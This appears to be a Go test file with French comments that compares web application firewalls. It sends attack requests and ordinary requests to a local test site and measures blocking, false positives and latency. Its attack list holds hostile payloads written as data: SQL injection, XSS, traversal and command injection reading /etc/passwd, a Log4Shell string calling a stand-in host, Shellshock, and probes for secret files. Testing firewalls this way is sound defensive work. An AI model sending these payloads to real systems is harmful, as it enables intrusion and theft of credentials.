// Comparaison des WAF, lancée par ../wafcompare/run.sh qui fixe WAF_ENGINE
// (« crs », « crs-wasi » ou « appsec »). Ignorée dans le banc ordinaire. Ces
// tests mesurent sans rien exiger : ils servent à choisir.
package phase0

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"testing"
	"time"
)

// loadEngine charge site.test derrière le WAF désigné par WAF_ENGINE.
func loadEngine(t *testing.T) (string, *http.Client) {
	t.Helper()
	engine := os.Getenv("WAF_ENGINE")
	var cfg map[string]any
	switch engine {
	case "":
		t.Skip("réservé à wafcompare/run.sh")
	case "crs", "crs-wasi":
		cfg = baseConfig([]any{proxyRoute("site.test", wafHandler())})
	case "appsec":
		cfg = baseConfig([]any{proxyRoute("site.test", map[string]any{"handler": "appsec"})})
		cfg["apps"].(map[string]any)["crowdsec"] = map[string]any{
			"api_url":          "http://crowdsec:8080",
			"api_key":          crowdsecKey,
			"appsec_url":       "http://crowdsec:7422",
			"appsec_fail_open": false,
			// Corps inspecté en entier jusqu'à 2 Mio, pour comparer à CRS.
			"appsec_max_body_bytes": 2 << 20,
			"appsec_timeout":        "60s",
		}
	default:
		t.Fatalf("WAF_ENGINE inconnu : %q", engine)
	}
	mustLoad(t, cfg)
	c := newClient(t, false, nil)
	getEventually(t, c, "https://site.test/")
	c.Timeout = 2 * time.Minute
	return engine, c
}

// send émet une requête et renvoie son statut.
func send(t *testing.T, c *http.Client, method, target string, headers map[string]string, body string) int {
	t.Helper()
	req, err := http.NewRequest(method, "https://site.test"+target, strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := c.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return resp.StatusCode
}

// TestCompareDetection compte les attaques bloquées et les faux positifs.
func TestCompareDetection(t *testing.T) {
	engine, c := loadEngine(t)
	form := map[string]string{"Content-Type": "application/x-www-form-urlencoded"}
	q := url.QueryEscape
	attacks := []struct {
		name, method, target string
		headers              map[string]string
		body                 string
	}{
		{"injection SQL", "GET", "/?q=" + q("1' OR '1'='1"), nil, ""},
		{"injection SQL union", "GET", "/?id=" + q("1 UNION SELECT login,password FROM users--"), nil, ""},
		{"injection SQL formulaire", "POST", "/", form, "u=" + q("admin'--") + "&p=x"},
		{"XSS", "GET", "/?q=" + q("<script>alert(1)</script>"), nil, ""},
		{"XSS attribut", "GET", "/?q=" + q(`"><img src=x onerror=alert(1)>`), nil, ""},
		{"traversée de chemin", "GET", "/?file=" + q("../../../../etc/passwd"), nil, ""},
		{"commande système", "GET", "/?cmd=" + q("; cat /etc/passwd"), nil, ""},
		{"Log4Shell", "GET", "/", map[string]string{"User-Agent": "${jndi:ldap://x.example/a}"}, ""},
		{"Shellshock", "GET", "/", map[string]string{"User-Agent": "() { :; }; /bin/id"}, ""},
		{"fichier .env", "GET", "/.env", nil, ""},
		{"dépôt .git", "GET", "/.git/config", nil, ""},
		{"inclusion distante PHP", "GET", "/?page=" + q("php://filter/convert.base64-encode/resource=index"), nil, ""},
	}
	blocked := 0
	var missed []string
	for _, a := range attacks {
		if send(t, c, a.method, a.target, a.headers, a.body) == http.StatusForbidden {
			blocked++
		} else {
			missed = append(missed, a.name)
		}
	}
	normal := []struct{ method, target, contentType, body string }{
		{"GET", "/?q=" + q("recette de tarte aux pommes"), "", ""},
		{"GET", "/?q=" + q("select the best option from the list"), "", ""},
		{"GET", "/?q=" + q("l'été à L'Haÿ-les-Roses"), "", ""},
		{"GET", "/?redirect=" + q("https://exemple.fr/compte?onglet=2"), "", ""},
		{"POST", "/", "application/json", `{"commentaire":"Utilisez <b>gras</b> et 1 < 2"}`},
		{"POST", "/", "application/json", `{"doc":"Lancez cd .. puis ls pour voir les fichiers"}`},
		{"POST", "/", "application/x-www-form-urlencoded", "mdp=" + q("P@ss'w0rd;--!") + "&nom=O'Brien"},
		{"PUT", "/", "application/json", `{"actif":true}`},
		{"DELETE", "/", "", ""},
	}
	var refused []string
	for _, n := range normal {
		h := map[string]string{}
		if n.contentType != "" {
			h["Content-Type"] = n.contentType
		}
		// Le service d'exemple ne connaît que GET et POST sur / : seul 403 compte.
		if send(t, c, n.method, n.target, h, n.body) == http.StatusForbidden {
			refused = append(refused, fmt.Sprintf("%s %s %s", n.method, n.target, n.body))
		}
	}
	t.Logf("RESULTAT %s attaques bloquées %d/%d ; manquées : %v", engine, blocked, len(attacks), missed)
	t.Logf("RESULTAT %s faux positifs %d/%d : %v", engine, len(refused), len(normal), refused)
}

// TestCompareCost mesure le temps de réponse (médiane de 3) selon la taille.
func TestCompareCost(t *testing.T) {
	engine, c := loadEngine(t)
	bodies := []struct {
		name, contentType, body string
	}{{"GET", "", ""}}
	for _, size := range []int{116 << 10, 1 << 20} {
		text := strings.Repeat("bonjour le monde ", size/17)
		bodies = append(bodies,
			struct{ name, contentType, body string }{fmt.Sprintf("formulaire %d Kio", size>>10), "application/x-www-form-urlencoded", "q=" + text},
			struct{ name, contentType, body string }{fmt.Sprintf("JSON %d Kio", size>>10), "application/json", `{"q":"` + text + `"}`})
	}
	for _, b := range bodies {
		method, headers := "GET", map[string]string{}
		if b.body != "" {
			method, headers["Content-Type"] = "POST", b.contentType
		}
		var times []time.Duration
		var code int
		for range 3 {
			start := time.Now()
			code = send(t, c, method, "/", headers, b.body)
			times = append(times, time.Since(start))
		}
		lo, mid, hi := times[0], times[1], times[2]
		median := max(min(lo, mid), min(max(lo, mid), hi))
		t.Logf("RESULTAT %s %s : statut %d, %v", engine, b.name, code, median.Round(100*time.Microsecond))
	}
}
